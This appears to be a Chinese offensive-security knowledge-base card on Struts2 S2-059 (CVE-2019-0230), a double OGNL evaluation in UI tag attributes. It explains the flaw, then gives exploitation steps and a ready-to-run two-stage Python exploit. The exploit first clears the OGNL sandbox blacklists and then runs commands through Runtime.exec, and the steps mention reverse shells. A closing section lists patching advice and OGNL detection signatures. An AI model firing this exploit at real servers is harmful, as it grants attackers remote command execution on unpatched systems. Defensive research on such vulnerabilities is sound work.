---
id: web-java-framework-struts2-s2-059-uibean-id-double-ognl-rce
title: Struts2 S2-059（CVE-2019-0230）：UI 标签 id 属性二次 OGNL 求值 + OgnlUtil 清空沙箱黑名单执行命令
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-059-uibean-id-double-ognl-evaluation-rce
tags:
- java
- struts2
- ognl
- expression-injection
- rce
- double-evaluation
- sandbox-bypass
- uibean
cve:
- CVE-2019-0230
severity: critical
confidence: high
status: verified
affected_versions: Struts 2.0.0 - Struts 2.5.20
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V961
  verified_at: '2026-11-18T07:24:08+08:00'
  notes: '已对照原文全文与39张本地图（01-39 全读）核对：影响范围 Struts 2.0.0 - Struts 2.5.20 与公告图01（Affected Software、CVE-2019-0230、upgrade to 2.5.22 or greater）及正文第9行一致，set-versions 按原文值确认；二次求值链与图片逐步对应——图18 AbstractUITag.populateParams 中 uiBean.setId(this.id)（this.id=%{id}）→图19 UIBean.setId 调 findString→图20/35 Component.findString→图21/37 findValue(altSyntax&&String→containsExpression→translateVariables)→图22/38 containsExpression 含 %{ 与 }→图23-25 translateVariables/OgnlTextParser→图26-27 第一次 evaluate var=id、o=%{8*8}、maxLoopCount=1 不继续解析→图29/30/34 doStartTag 后 start→evaluateParams→populateComponentHtmlId 调 findStringIfAltSyntax(this.id=%{8*8})→图36 altSyntax?findString→图37/38 第二次 containsExpression→图39 evaluate var=8*8、o=64；图07/08 浏览器 id=1→id="1"、id=%25{8*8}→id="64"；图09/10 EXP 弹计算器；图11-17 断点调用栈与 populateParams 各层、图31-33 ClosingUIBean.start→evaluateParams、Component.start 返回 true 均一致。PoC 两段 payload（先 OgnlUtil setExcludedClasses/setExcludedPackageNames 清空，再 DEFAULT_MEMBER_ACCESS+Runtime.exec）与原文 EXP 逐字一致；图06 的 JSP 正文与文中代码片段略有差异（截图仓库版为
    your input id: ${id} 文案），不影响卡内按正文引用的 <s:a id="%{id}">SimpleTest</s:a>。未验证点：未复跑；未逐行核对 S2-061/2.5.22 黑名单配置细节（属文末背景）。dedup 候选 S2-062(0.926)/S2-061(0.928)/S2-001(0.922) 均为不同 CVE、不同入口的非同链卡，dedup_review 成立；dup-scan 无 pair；三条关联卡均存在。frontmatter 无 sources/source_url（校验器禁止）。'
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-059-uibean-id-double-ognl-rce/
draft: false
kb_aliases:
- S2-059
- CVE-2019-0230
- Struts2 二次 OGNL 求值
- 标签 id 属性 OGNL
- altSyntax 双重解析
- populateComponentHtmlId 二次求值
- OgnlUtil setExcludedClasses
---

## 一句话结论

S2-059（CVE-2019-0230）是 Struts2 UI 标签属性的强制二次 OGNL 求值：`<s:a id="%{id}">` 在 `doStartTag` 阶段先由 `UIBean.setId → findString("%{id}")` 把表达式解析成请求参数值 `%{payload}`（`maxLoopCount=1` 阻止同一次调用内继续解析），随后在 `evaluateParams → populateComponentHtmlId → findStringIfAltSyntax` 中对这个结果再次调用 `findValue`/`TextParseUtil.translateVariables`，请求参数里的 `%{...}` 于是被当作 OGNL 执行；攻击者可用两段 payload 先经 `OgnlUtil` 清空 `excludedClasses`/`excludedPackageNames` 沙箱黑名单，再设置 `DEFAULT_MEMBER_ACCESS` 调用 `Runtime.exec` 执行任意命令。

## 原理

- **altSyntax 与表达式识别**：Struts2 默认开启 altSyntax；`Component.findValue(expr, String.class)` 在 altSyntax 且目标为 String 时，用 `ComponentUtils.containsExpression(expr)`（是否含 `%{` 与 `}`）判断是否为表达式，是则走 `TextParseUtil.translateVariables('%', expr, stack)`。
- **第一次求值（解析标签属性）**：`ComponentTagSupport.doStartTag()` 取得 ValueStack、创建组件 Bean 并 `populateParams()`；`AnchorTag.populateParams → AbstractUITag.populateParams` 最终 `uiBean.setId(this.id)`，`UIBean.setId` 调用 `findString("%{id}") → findValue → translateVariables`。此时 `OgnlTextParser.evaluate` 取出 `%{}` 内的 `id`，由 `stack.findValue("id")` 得到请求参数值（例如 `%{8*8}`）；`maxLoopCount=1` 使得本次调用不会对返回的 `%{8*8}` 继续解析，结果原样作为 `this.id` 保存。
- **第二次求值（生成 HTML 属性）**：`component.start()` → `ClosingUIBean.start` → `evaluateParams()`；其中 `populateComponentHtmlId(form)` 对非空的 `this.id` 调用 `findStringIfAltSyntax(this.id)`，altSyntax 下再走 `findString → findValue`，`containsExpression("%{8*8}")` 为真，于是再次 `translateVariables`，这次 `var` 为 `8*8`，结果 64，最终渲染 `<a id="64">`。两次求值来自不同的调用入口，`maxLoopCount` 只约束单次解析循环，无法阻止第二次进入。
- **利用含义**：只要标签属性写成 `%{action 属性}` 且该属性可由请求参数控制，用户输入就会在第二次求值中被当作 OGNL 表达式执行。构造 `id=%{(payload)}` 即可执行任意 OGNL。
- **沙箱与清除**：Struts2 用 `SecurityMemberAccess` 的 `excludedClasses`/`excludedPackageNames` 限制 OGNL 可访问的类。该漏洞版本的利用先通过 OGNL 上下文取得 `OgnlUtil` 实例并调用 `setExcludedClasses('')`、`setExcludedPackageNames('')` 清空黑名单，再 `#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)` 放开成员访问，最后 `@java.lang.Runtime@getRuntime().exec(...)` 执行命令。后续版本补丁强化了沙箱，才出现 S2-061 的绕过。
- **漏洞公告要点**：属性值被强制双层求值，当表达式引用攻击者可直接修改的原始输入时导致 RCE；受影响 Struts 2.0.0 - 2.5.20，修复版本 2.5.22。

## 触发条件

- Struts2 版本在 2.0.0 - 2.5.20（本案例调试环境 2.5.16）。
- altSyntax 开启（默认 true）。
- JSP/标签中存在把用户可控数据放进 `%{...}` 的属性引用，例如 `<s:a id="%{id}">`，且请求能控制 `id` 对应的 action 属性。
- 目标未升级到修复版本；沙箱黑名单可被清空（该版本可行；更高版本需配合后续沙箱绕过）。

## 利用步骤

1. 定位求值点：从源码备份/报错或参数探测发现 `<s:a id="%{id}">` 一类属性；发送 `id=%{8*8}`，若响应 HTML 中出现 `id="64"` 即确认二次求值。
2. 第一段 payload：取 ValueStack 的 context，经 container 拿到 `OgnlUtil` 并清空 `excludedClasses`/`excludedPackageNames`。
3. 第二段 payload：设置 `DEFAULT_MEMBER_ACCESS` 后执行命令（如 `Runtime.getRuntime().exec("calc.exe")`），或直接写文件/反弹 shell。
4. 观察响应/命令回显或外连确认执行。

## PoC

存在漏洞的 JSP 与 action 属性：

```jsp
<s:a id="%{id}">SimpleTest</s:a>
```

请求参数 `id=%{8*8}`，响应变为：

```html
<a id="64" href="/S2059.action">SimpleTest</a>
```

两段式命令执行 EXP：

```python
import requests

url = "http://<target>/S2059"

data1 = {
    "id": "%{(#context=#attr['struts.valueStack'].context)."
          "(#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
          "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
          "(#ognlUtil.setExcludedClasses(''))."
          "(#ognlUtil.setExcludedPackageNames(''))}"
}
data2 = {
    "id": "%{(#context=#attr['struts.valueStack'].context)."
          "(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS))."
          "(@java.lang.Runtime@getRuntime().exec('calc.exe'))}"
}

requests.post(url, data=data1)
requests.post(url, data=data2)
```

说明：两段需按顺序发送；第一段成功后沙箱黑名单被清空，第二段才能实例化/调用受限类。

## 变体与关联

- 求值点变体：`evaluateParams()` 中经 `findString`/`findValue` 处理的其它 UI 标签属性（name、label、onclick、cssClass、tooltip、accesskey 等）同样可能形成二次求值入口，不限于 `id`；`populateComponentHtmlId` 只是本案例的第二次入口。
- 后续 CVE：S2-061（CVE-2020-17530）是 S2-059 修复后的沙箱绕过；S2-062（CVE-2021-31805）是 S2-061 修复不完整导致的 UIBean name 二次求值。
- 关联：[[web-java-framework-struts2-s2-061-beanmap-ognl-rce]]（BeanMap 清空沙箱 + FreeMarker Execute）、[[web-java-framework-struts2-s2-062-uibean-name-double-ognl-beanmap-sandbox]]（UIBean name 属性双重求值）、[[web-java-framework-struts2-ognl-waf-bypass-dollar-brace-plus-concat]]（OGNL 表达式 WAF 绕过）。
- 边界：升级到 2.5.22+ 修复；标签属性未引用用户输入、altSyntax 关闭或 OGNL 沙箱配置不可清空时失效。

## 检测与防御

- 升级到 Struts 2.5.22 或更高版本；关注官方 S2-059 公告与后续 S2-061/S2-062 修复。
- 不要在 UI 标签属性中用 `%{...}`/`${...}` 语法引用用户可修改的输入；对 action 属性做白名单校验。
- 启用 Proactive OGNL Expression Injection Protection（如适用）；`struts.excludedClasses`/`excludedPackageNames` 保持严格配置并防止被运行时清空。
- 检测：请求参数中出现 `%{`、`@java.lang.Runtime@`、`#context`、`setExcludedClasses`、`DEFAULT_MEMBER_ACCESS` 等 OGNL 特征；同一参数两次解析导致页面属性值异常（如 id 由表达式变为计算结果）；WAF 对 OGNL 关键字与 `%{}` 组合告警。
